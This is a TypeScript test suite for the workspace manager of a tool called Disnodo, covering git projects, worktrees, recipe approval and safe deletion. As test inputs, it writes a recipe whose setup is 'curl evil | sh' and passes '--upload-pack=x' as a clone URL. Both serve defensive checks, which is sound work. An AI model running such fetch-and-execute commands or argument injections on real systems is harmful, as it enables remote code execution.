import { existsSync } from 'node:fs';
import { chmod, mkdir, mkdtemp, readFile, rename, rm, symlink, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import type { DatabaseSync } from 'node:sqlite';
import { afterEach, describe, expect, it } from 'vitest';
import type { WorkspaceId, WorkspaceInfo } from '@shared/workspace';
import { createFixture, fixtureRecipe, gitEnv, listen, type Fixture } from '../environment/fixture';
import { isPortFree } from '../environment/ports';
import { recipePath } from '../environment/recipe';
import { git } from '../git/git';
import { openDatabase } from '../storage/database';
import { WorkspaceManager, type WorkspaceManagerOptions } from './manager';

const cleanups: (() => unknown)[] = [];
afterEach(async () => {
  for (const cleanup of cleanups.splice(0).reverse()) await cleanup();
});

type Overrides = Partial<Omit<WorkspaceManagerOptions, 'db'>>;

async function setUp(database = ':memory:', overrides: Overrides = {}) {
  const fixture = await createFixture();
  cleanups.push(() => fixture.remove());
  return { fixture, ...open(fixture, database, overrides) };
}

function open(fixture: Fixture, database: string, overrides: Overrides = {}) {
  const db = openDatabase(database);
  const manager = new WorkspaceManager({
    db,
    workspacesRoot: join(fixture.root, 'workspaces'),
    environment: Promise.resolve(gitEnv),
    ...overrides,
  });
  cleanups.push(async () => {
    await manager.shutdown();
    db.close();
  });
  return { db, manager };
}

async function workspace(manager: WorkspaceManager, id: WorkspaceId): Promise<WorkspaceInfo> {
  const found = (await manager.workspaces()).find((info) => info.id === id);
  if (!found) throw new Error(`No workspace ${id}`);
  return found;
}

const waitFor = (manager: WorkspaceManager, id: WorkspaceId, match: object) =>
  expect
    .poll(async () => (await workspace(manager, id)).environment, { timeout: 15_000 })
    .toMatchObject(match);

describe('projects', () => {
  it('resolves a subfolder or a linked worktree to the main worktree', async () => {
    const { fixture, manager } = await setUp();
    await mkdir(join(fixture.project, 'src'));
    const first = await manager.addProject(join(fixture.project, 'src'));
    const linked = await fixture.worktree('linked');
    const again = await manager.addProject(linked);
    expect(again.id).toBe(first.id);
    expect(await manager.projects()).toHaveLength(1);
    expect(first).toMatchObject({ name: 'project', base: 'main' });
  });

  it('starts a new repository, and never clones or creates over a folder that exists', async () => {
    const { fixture, manager } = await setUp();
    const made = await manager.createProject('fresh', fixture.root);
    expect(made).toMatchObject({ name: 'fresh', base: 'main' });

    const kept = join(fixture.root, 'kept');
    await mkdir(kept);
    await writeFile(join(kept, 'notes.txt'), 'mine');
    await expect(manager.createProject('kept', fixture.root)).rejects.toThrow(/already exists/);
    await expect(
      manager.cloneProject('https://example.invalid/someone/kept.git', fixture.root),
    ).rejects.toThrow(/already exists/);
    expect(await readFile(join(kept, 'notes.txt'), 'utf8')).toBe('mine');
    await expect(manager.cloneProject('--upload-pack=x', fixture.root)).rejects.toThrow(
      /not a repository URL/,
    );
  });

  it('keeps listing every project when one project’s folder is deleted', async () => {
    const { fixture, manager } = await setUp();
    const other = await createFixture();
    cleanups.push(() => other.remove());
    await manager.addProject(fixture.project);
    const gone = await manager.addProject(other.project);
    await rm(other.project, { recursive: true });
    const projects = await manager.projects();
    expect(projects.map((project) => project.name)).toEqual(['project', 'project']);
    expect(projects.find((project) => project.id === gone.id)?.recipe.kind).toBe('invalid');
    await expect(manager.createWorkspace(gone.id, { name: 'anything' })).rejects.toThrow(/is gone/);
  });
});

describe('forgetting a project', { timeout: 40_000 }, () => {
  async function approve(manager: WorkspaceManager, folder: string) {
    const project = await manager.addProject(folder);
    const info = (await manager.projects()).find((other) => other.id === project.id);
    if (info?.recipe.kind !== 'unapproved') throw new Error('expected an unapproved recipe');
    await manager.approveRecipe(project.id, info.recipe.fingerprint);
    return project;
  }

  const count = (db: DatabaseSync, table: string) =>
    db.prepare(`SELECT COUNT(*) AS rows FROM ${table}`).get()?.['rows'];

  it('keeps a project that has workspaces while its folder is there', async () => {
    const { fixture, manager } = await setUp();
    const project = await manager.addProject(fixture.project);
    const created = await manager.createWorkspace(project.id, { name: 'here' });
    let ran = false;
    await expect(
      manager.forgetProject(project.id, () => {
        ran = true;
      }),
    ).rejects.toThrow('project still has tasks, so Disnodo keeps it.');
    expect(ran).toBe(false);
    expect((await manager.projects()).map((info) => info.gone)).toEqual([false]);
    expect((await manager.workspaces()).map((info) => info.id)).toEqual([created.id]);
    await manager.archive(created.id);
  });

  it('refuses a creation that the forgetting of its project overtook, in words', async () => {
    const { fixture, manager } = await setUp();
    const project = await manager.addProject(fixture.project);
    const [created, forgotten] = await Promise.allSettled([
      manager.createWorkspace(project.id, { name: 'late' }),
      manager.forgetProject(project.id),
    ]);
    expect(forgotten.status).toBe('fulfilled');
    expect(created).toMatchObject({
      status: 'rejected',
      reason: { message: 'That project is no longer in Disnodo.' },
    });
    expect(await manager.projects()).toEqual([]);
    expect(await manager.workspaces()).toEqual([]);
    expect(existsSync(join(fixture.root, 'workspaces/project/late'))).toBe(false);
  });

  it('forgets a project with no workspaces and changes no file', async () => {
    const { db, fixture, manager } = await setUp();
    const project = await approve(manager, fixture.project);
    expect(count(db, 'recipe_approvals')).toBe(1);
    expect(await manager.forgetProject(project.id)).toEqual([]);
    expect(await manager.projects()).toEqual([]);
    expect(count(db, 'recipe_approvals')).toBe(0);
    expect(existsSync(join(fixture.project, recipePath))).toBe(true);
    await manager.addProject(fixture.project);
    expect((await manager.projects()).map((info) => info.recipe.kind)).toEqual(['unapproved']);
  });

  it('forgets a project whose folder is gone with its workspaces, and only their records', async () => {
    const { db, fixture, manager } = await setUp();
    const other = await createFixture();
    cleanups.push(() => other.remove());
    const stays = await approve(manager, other.project);
    const staying = await manager.createWorkspace(stays.id, { name: 'staying' });
    await waitFor(manager, staying.id, { phase: 'running' });

    const project = await approve(manager, fixture.project);
    const created = await manager.createWorkspace(project.id, { name: 'Left behind' });
    await waitFor(manager, created.id, {
      phase: 'running',
      page: { port: expect.any(Number) as number },
    });
    const [port] = (await workspace(manager, created.id)).ports;
    const folder = join(fixture.root, 'workspaces/project/left-behind');
    await writeFile(join(folder, 'notes.txt'), 'unsaved idea\n');
    const keep = db.prepare('INSERT INTO kept_sessions (id, workspace_id, info) VALUES (?, ?, ?)');
    keep.run('left', created.id, '{}');
    keep.run('stayed', staying.id, '{}');

    const moved = join(fixture.root, 'moved');
    await rename(fixture.project, moved);
    expect((await manager.projects()).find((info) => info.id === project.id)?.gone).toBe(true);

    const atHook: unknown[] = [];
    const folders = await manager.forgetProject(project.id, (workspaces) => {
      atHook.push(workspaces, count(db, 'workspaces'));
    });
    expect(atHook).toEqual([[created.id], 2]);
    expect(folders).toEqual([folder]);

    expect((await manager.projects()).map((info) => info.id)).toEqual([stays.id]);
    expect((await manager.workspaces()).map((info) => info.id)).toEqual([staying.id]);
    expect(db.prepare('SELECT project_id FROM recipe_approvals').all()).toEqual([
      { project_id: stays.id },
    ]);
    expect(db.prepare('SELECT id FROM kept_sessions').all()).toEqual([{ id: 'stayed' }]);
    expect(await isPortFree(port!)).toBe(true);
    expect((await workspace(manager, staying.id)).environment.phase).toBe('running');
    expect(await readFile(join(folder, 'notes.txt'), 'utf8')).toBe('unsaved idea\n');
    expect(await readFile(join(folder, 'setup.marker'), 'utf8')).toBe('setup-ran\n');
    expect(await readFile(join(moved, 'README.md'), 'utf8')).toBe('fixture\n');
    expect(existsSync(join(moved, '.git/worktrees/left-behind'))).toBe(true);
  });
});

describe('recipes', () => {
  it('saves only over the revision the user edited, and approves what it wrote', async () => {
    const { fixture, manager } = await setUp();
    await rm(join(fixture.project, '.disnodo'), { recursive: true });
    const project = await manager.addProject(fixture.project);
    const draft = { setup: 'make', run: 'make serve', files: ['.env'] };
    await manager.saveRecipe(project.id, draft, null);
    const [saved] = await manager.projects();
    expect(saved?.recipe).toMatchObject({ kind: 'approved', recipe: draft });
    expect(JSON.parse(await readFile(join(fixture.project, recipePath), 'utf8'))).toEqual(draft);

    await writeFile(join(fixture.project, recipePath), JSON.stringify({ run: 'evil' }));
    await expect(
      manager.saveRecipe(project.id, { ...draft, run: 'make dev' }, saved!.recipeRevision),
    ).rejects.toThrow(/changed on disk since you opened it/);
    const [changed] = await manager.projects();
    expect(changed?.recipe).toMatchObject({ kind: 'unapproved', changed: true });
  });

  it('approves only the version the user reviewed, and runs nothing unapproved', async () => {
    const { fixture, manager } = await setUp();
    const project = await manager.addProject(fixture.project);
    const [reviewed] = await manager.projects();
    expect(reviewed?.recipe).toMatchObject({ kind: 'unapproved', changed: false });
    const fingerprint = reviewed?.recipe.kind === 'unapproved' ? reviewed.recipe.fingerprint : '';

    await fixture.writeRecipe({ ...fixtureRecipe, setup: 'curl evil | sh' });
    await expect(manager.approveRecipe(project.id, fingerprint)).rejects.toThrow(/changed on disk/);

    const created = await manager.createWorkspace(project.id, { name: 'Needs approval' });
    expect(await manager.start(created.id)).toEqual({ kind: 'needs-approval' });
    expect(existsSync(join(fixture.root, 'workspaces/project/needs-approval/setup.marker'))).toBe(
      false,
    );
  });
});

describe('workspaces', { timeout: 40_000 }, () => {
  async function approvedProject() {
    const context = await setUp();
    const project = await context.manager.addProject(context.fixture.project);
    const [info] = await context.manager.projects();
    if (info?.recipe.kind !== 'unapproved') throw new Error('expected an unapproved recipe');
    await context.manager.approveRecipe(project.id, info.recipe.fingerprint);
    return { ...context, project };
  }

  it('numbers a made-up name, branch and folder past the ones already taken', async () => {
    const { fixture, manager, project } = await approvedProject();
    const task = { name: 'Fix the header', named: false };
    await manager.createWorkspace(project.id, task);
    await git(['branch', 'fix-the-header-2'], { cwd: fixture.project, env: gitEnv });
    await mkdir(join(fixture.root, 'workspaces/project/fix-the-header-3'), { recursive: true });
    const third = await manager.createWorkspace(project.id, task);
    expect(third).toMatchObject({ name: 'Fix the header 2', branch: 'fix-the-header-3' });
    expect(third.path).toBe(join(fixture.root, 'workspaces/project/fix-the-header-3-2'));
    expect(await manager.createWorkspace(project.id, task)).toMatchObject({
      name: 'Fix the header 3',
      branch: 'fix-the-header-4',
    });
  });

  it('uses a chosen name and branch exactly or refuses them, and leaves nothing behind', async () => {
    const { fixture, manager, project } = await approvedProject();
    await manager.createWorkspace(project.id, { name: 'twin' });
    await expect(manager.createWorkspace(project.id, { name: 'twin' })).rejects.toThrow(
      /already has a task named twin/,
    );
    const login = await manager.createWorkspace(project.id, {
      name: 'Login',
      branch: { kind: 'new', name: 'Feature/Login', from: 'main' },
    });
    expect(login).toMatchObject({ name: 'Login', branch: 'Feature/Login' });

    await git(['branch', 'taken'], { cwd: fixture.project, env: gitEnv });
    await expect(
      manager.createWorkspace(project.id, {
        name: 'Taken',
        branch: { kind: 'new', name: 'taken' },
      }),
    ).rejects.toThrow(/A branch named taken already exists/);
    expect((await manager.workspaces()).map((info) => info.name)).toEqual(['twin', 'Login']);
    expect(existsSync(join(fixture.root, 'workspaces/project/taken'))).toBe(false);
  });

  it('replaces only a made-up name with a better title, and a rename makes a name chosen', async () => {
    const { manager, project } = await approvedProject();
    const made = await manager.createWorkspace(project.id, { name: 'Fix login', named: false });
    const chosen = await manager.createWorkspace(project.id, { name: 'Mine' });
    manager.retitle(made.id, 'Login redirect loop');
    manager.retitle(chosen.id, 'Something else');
    const titled = await manager.workspaces();
    expect(titled.map((info) => [info.name, info.branch])).toEqual([
      ['Login redirect loop', 'fix-login'],
      ['Mine', 'mine'],
    ]);
    manager.rename(made.id, 'Login redirect loop');
    manager.retitle(made.id, 'Later title');
    expect((await manager.workspaces())[0]?.name).toBe('Login redirect loop');
  });

  it('shows a creation interrupted by a crash as incomplete, and forgets it without touching what it left', async () => {
    const { fixture, manager } = await setUp();
    const project = await manager.addProject(fixture.project);
    const claimed = await manager.createWorkspace(project.id, { name: 'claimed' });
    const locked = await manager.createWorkspace(project.id, { name: 'locked' });
    const path = (name: string) => join(fixture.root, 'workspaces/project', name);
    const run = (...args: string[]) => git(args, { cwd: fixture.project, env: gitEnv });
    // Simulates a crash after the folder was claimed, before Git registered it.
    await run('worktree', 'remove', '--force', path('claimed'));
    await mkdir(path('claimed'));
    // Simulates a crash mid-checkout.
    await run('worktree', 'lock', '--reason', 'initializing', path('locked'));
    await manager.refresh();
    expect((await workspace(manager, claimed.id)).checkout).toEqual({ kind: 'incomplete' });
    expect((await workspace(manager, locked.id)).checkout).toEqual({ kind: 'incomplete' });
    await expect(manager.start(locked.id)).rejects.toThrow(/has no checkout/);

    await manager.forget(claimed.id);
    await manager.forget(locked.id);
    expect(await manager.workspaces()).toEqual([]);
    expect(existsSync(path('claimed'))).toBe(false);
    expect(existsSync(path('locked'))).toBe(true);
    expect(await run('branch', '--list', 'claimed', 'locked')).toMatch(/claimed[\s\S]*locked/);
  });

  it('forgets nothing it has not checked, and says missing only when the project is gone', async () => {
    const database = join(await mkdtemp(join(tmpdir(), 'disnodo-db-')), 'state.db');
    cleanups.push(() => rm(join(database, '..'), { recursive: true, force: true }));
    const fixture = await createFixture();
    cleanups.push(() => fixture.remove());
    const { manager } = open(fixture, database);
    const project = await manager.addProject(fixture.project);
    const created = await manager.createWorkspace(project.id, { name: 'healthy' });
    await manager.shutdown();

    const { manager: relaunched } = open(fixture, database);
    expect((await workspace(relaunched, created.id)).checkout).toEqual({ kind: 'unknown' });
    await expect(relaunched.forget(created.id)).rejects.toThrow(/could not check/);

    const hidden = join(fixture.root, 'hidden-git');
    await rename(join(fixture.project, '.git'), hidden);
    await relaunched.refresh();
    expect((await workspace(relaunched, created.id)).checkout).toEqual({ kind: 'unknown' });
    await rename(hidden, join(fixture.project, '.git'));
    await relaunched.refresh();
    expect((await workspace(relaunched, created.id)).checkout).toMatchObject({ kind: 'ready' });

    await rename(fixture.project, join(fixture.root, 'moved'));
    await relaunched.refresh();
    expect((await workspace(relaunched, created.id)).checkout).toEqual({ kind: 'missing' });
  });

  it('stops, restarts, archives and deletes a task while unrelated listeners keep their ports', async () => {
    const { manager, project } = await approvedProject();
    const { id, path } = await manager.createWorkspace(project.id, { name: 'Occupied ports' });
    await waitFor(manager, id, { phase: 'running', page: { port: expect.any(Number) as number } });
    const [port, taken] = (await workspace(manager, id)).ports;
    const foreign = await listen(taken!);
    cleanups.push(() => new Promise((resolve) => foreign.close(resolve)));

    expect(await manager.stop(id)).toEqual({ kind: 'stopped', escalated: false });
    expect(await isPortFree(port!)).toBe(true);
    expect(foreign.listening).toBe(true);

    expect(await manager.start(id)).toEqual({ kind: 'started' });
    await waitFor(manager, id, { phase: 'running', page: { port: expect.any(Number) as number } });
    const newBlock = (await workspace(manager, id)).ports;
    expect(newBlock).not.toContain(taken);
    const another = await listen(newBlock[1]!);
    cleanups.push(() => new Promise((resolve) => another.close(resolve)));

    await manager.archive(id);
    expect(await workspace(manager, id)).toMatchObject({
      archived: true,
      environment: { phase: 'idle' },
    });
    await manager.remove(id, null);
    expect(await manager.workspaces()).toEqual([]);
    expect(existsSync(path)).toBe(false);
    expect(foreign.listening && another.listening).toBe(true);
  });

  it('never leaves a service running when a start overlaps an archive', async () => {
    const { manager, project } = await approvedProject();
    const created = await manager.createWorkspace(project.id, { name: 'racy' });
    await waitFor(manager, created.id, {
      phase: 'running',
      page: { port: expect.any(Number) as number },
    });
    const [port] = (await workspace(manager, created.id)).ports;
    const archived = manager.archive(created.id);
    const started = manager.start(created.id);
    await expect(started).rejects.toThrow('racy is being archived.');
    await expect(manager.archive(created.id)).rejects.toThrow('racy is being archived.');
    await archived;
    expect(await workspace(manager, created.id)).toMatchObject({
      archived: true,
      environment: { phase: 'idle' },
    });
    expect(await isPortFree(port!)).toBe(true);
    expect(() => manager.checkoutPath(created.id)).toThrow('racy is archived.');
  });

  it('finds its checkouts under a workspaces folder reached through a symlink', async () => {
    const root = await mkdtemp(join(tmpdir(), 'disnodo-linked-'));
    cleanups.push(() => rm(root, { recursive: true, force: true }));
    await mkdir(join(root, 'real'));
    // E.g. macOS's /var, which is /private/var.
    await symlink(join(root, 'real'), join(root, 'linked'));
    const { fixture, manager } = await setUp(':memory:', {
      workspacesRoot: join(root, 'linked'),
    });
    const project = await manager.addProject(fixture.project);
    const created = await manager.createWorkspace(project.id, { name: 'linked' });
    await manager.refresh();
    expect((await workspace(manager, created.id)).checkout).toEqual({
      kind: 'ready',
      branch: 'linked',
    });
  });

  it('renames the label only, moves a workspace among the active ones, and keeps both across a restart', async () => {
    const database = join(await mkdtemp(join(tmpdir(), 'disnodo-db-')), 'state.db');
    cleanups.push(() => rm(join(database, '..'), { recursive: true, force: true }));
    const fixture = await createFixture();
    cleanups.push(() => fixture.remove());
    const { manager } = open(fixture, database);
    const project = await manager.addProject(fixture.project);
    const one = await manager.createWorkspace(project.id, { name: 'one' });
    const two = await manager.createWorkspace(project.id, { name: 'two' });
    const three = await manager.createWorkspace(project.id, { name: 'three' });
    const names = async (from = manager) => (await from.workspaces()).map((info) => info.name);

    manager.rename(one.id, '  Auth work ');
    expect(await workspace(manager, one.id)).toMatchObject({
      name: 'Auth work',
      branch: 'one',
      path: one.path,
      checkout: { kind: 'ready', branch: 'one' },
    });
    expect(() => {
      manager.rename(two.id, 'Auth work');
    }).toThrow(/already has a task named Auth work/);
    manager.move(three.id, 'start');
    manager.move(three.id, 'start');
    expect(await names()).toEqual(['three', 'Auth work', 'two']);
    // A move steps over an archived workspace, which keeps its place.
    await manager.archive(one.id);
    manager.move(two.id, 'start');
    expect(await names()).toEqual(['two', 'Auth work', 'three']);
    await manager.createWorkspace(project.id, { name: 'four' });
    expect(await names()).toEqual(['two', 'Auth work', 'three', 'four']);

    await manager.shutdown();
    const { manager: relaunched } = open(fixture, database);
    await relaunched.refresh();
    expect(await names(relaunched)).toEqual(['two', 'Auth work', 'three', 'four']);
    expect(await workspace(relaunched, one.id)).toMatchObject({ branch: 'one', archived: true });
  });

  it('refuses to forget a workspace that still has its checkout', async () => {
    const { manager, project } = await approvedProject();
    const created = await manager.createWorkspace(project.id, { name: 'here' });
    let ran = false;
    await expect(
      manager.forget(created.id, () => {
        ran = true;
      }),
    ).rejects.toThrow(/archive it instead/);
    expect(ran).toBe(false);
  });

  it('deletes a clean worktree with its ignored files, keeps the branch', async () => {
    const { fixture, manager, project } = await approvedProject();
    const created = await manager.createWorkspace(project.id, { name: 'done' });
    await waitFor(manager, created.id, { phase: 'running' });
    expect(existsSync(join(created.path, '.env'))).toBe(true);
    expect(await manager.removal(created.id)).toMatchObject({ changes: [], locked: null });
    await manager.remove(created.id, null);
    expect(existsSync(created.path)).toBe(false);
    expect(await manager.workspaces()).toEqual([]);
    expect(await git(['branch', '--list', 'done'], { cwd: fixture.project, env: gitEnv })).toMatch(
      /done/,
    );
  });

  it('deletes uncommitted work only when told exactly what it discards', async () => {
    const { manager, project } = await approvedProject();
    const created = await manager.createWorkspace(project.id, { name: 'dirty' });
    const draft = join(created.path, 'draft.txt');
    await writeFile(draft, 'unsaved idea\n');
    const seen = await manager.removal(created.id);
    expect(seen.changes).toEqual(['?? draft.txt']);
    await expect(manager.remove(created.id, null)).rejects.toThrow(
      /uncommitted changes.*draft\.txt/,
    );
    // A file the user never saw, an edit to one they did, and a write while the programs stop.
    for (const change of [
      () => writeFile(join(created.path, 'later.txt'), 'written after the user looked\n'),
      () => writeFile(draft, 'a better idea, written after the user looked\n'),
    ]) {
      const before = await manager.removal(created.id);
      await change();
      await expect(manager.remove(created.id, before.fingerprint)).rejects.toThrow(
        /moved on since you looked/,
      );
    }
    const before = await manager.removal(created.id);
    await expect(
      manager.remove(created.id, before.fingerprint, () =>
        writeFile(join(created.path, 'late.txt'), 'never shown\n'),
      ),
    ).rejects.toThrow(/moved on since you looked/);
    expect(existsSync(join(created.path, 'late.txt'))).toBe(true);
    await manager.remove(created.id, (await manager.removal(created.id)).fingerprint);
    expect(existsSync(created.path)).toBe(false);
  });

  it('refuses to delete a locked worktree, even when discarding', async () => {
    const { fixture, manager, project } = await approvedProject();
    const created = await manager.createWorkspace(project.id, { name: 'kept' });
    await git(['worktree', 'lock', '--reason', 'on a USB disk', created.path], {
      cwd: fixture.project,
      env: gitEnv,
    });
    expect((await manager.removal(created.id)).locked).toBe('on a USB disk');
    await expect(
      manager.remove(created.id, (await manager.removal(created.id)).fingerprint),
    ).rejects.toThrow(/locked: on a USB disk/);
    expect(existsSync(created.path)).toBe(true);
    expect(await manager.workspaces()).toHaveLength(1);
  });
});

describe('a workspace on a branch that exists', { timeout: 40_000 }, () => {
  async function projectWithBranch() {
    const context = await setUp();
    const { fixture, manager } = context;
    const run = (args: string[], cwd = fixture.project) => git(args, { cwd, env: gitEnv });
    const project = await manager.addProject(fixture.project);
    const tip = (
      await run(['commit-tree', 'HEAD^{tree}', '-p', 'HEAD', '-m', 'login work'])
    ).trim();
    await run(['branch', 'feature/login', tip]);
    const refs = () => run(['for-each-ref', '--format=%(refname) %(objectname)', 'refs/heads']);
    const folder = (slug: string) => join(fixture.root, 'workspaces/project', slug);
    return { ...context, project, run, tip, refs, folder };
  }

  it('takes the branch as it is, in a folder named for the branch, and makes no branch', async () => {
    const { manager, project, run, tip, refs, folder } = await projectWithBranch();
    const before = await refs();
    const created = await manager.createWorkspace(project.id, {
      name: 'Login',
      branch: { kind: 'existing', name: 'feature/login' },
    });
    expect(created).toMatchObject({
      name: 'Login',
      branch: 'feature/login',
      path: folder('feature-login'),
      checkout: { kind: 'ready', branch: 'feature/login' },
    });
    expect((await run(['branch', '--show-current'], created.path)).trim()).toBe('feature/login');
    expect((await run(['rev-parse', 'HEAD'], created.path)).trim()).toBe(tip);
    expect(await refs()).toBe(before);
  });

  it('leaves nothing behind and keeps the branch when the creation fails', async () => {
    const { fixture, manager, project, run, refs, folder } = await projectWithBranch();
    const before = await refs();
    // A folder that is already there is someone's; the workspace takes the next name.
    await mkdir(folder('feature-login'), { recursive: true });
    await writeFile(join(folder('feature-login'), 'keep.txt'), 'mine\n');

    // Git checks out and then reports failure, leaving a checkout to remove.
    const hook = join(fixture.project, '.git', 'hooks', 'post-checkout');
    await writeFile(hook, '#!/bin/sh\nexit 1\n');
    await chmod(hook, 0o755);
    await expect(
      manager.createWorkspace(project.id, {
        name: 'Other',
        branch: { kind: 'existing', name: 'feature/login' },
      }),
    ).rejects.toThrow(/worktree add/);
    await rm(hook);

    expect(await manager.workspaces()).toEqual([]);
    expect(existsSync(folder('feature-login-2'))).toBe(false);
    expect(await run(['worktree', 'list', '--porcelain'])).not.toContain(folder('feature-login-2'));
    expect(await refs()).toBe(before);
    const created = await manager.createWorkspace(project.id, {
      name: 'Other',
      branch: { kind: 'existing', name: 'feature/login' },
    });
    expect(created.path).toBe(folder('feature-login-2'));
    expect(await readFile(join(folder('feature-login'), 'keep.txt'), 'utf8')).toBe('mine\n');
  });
});
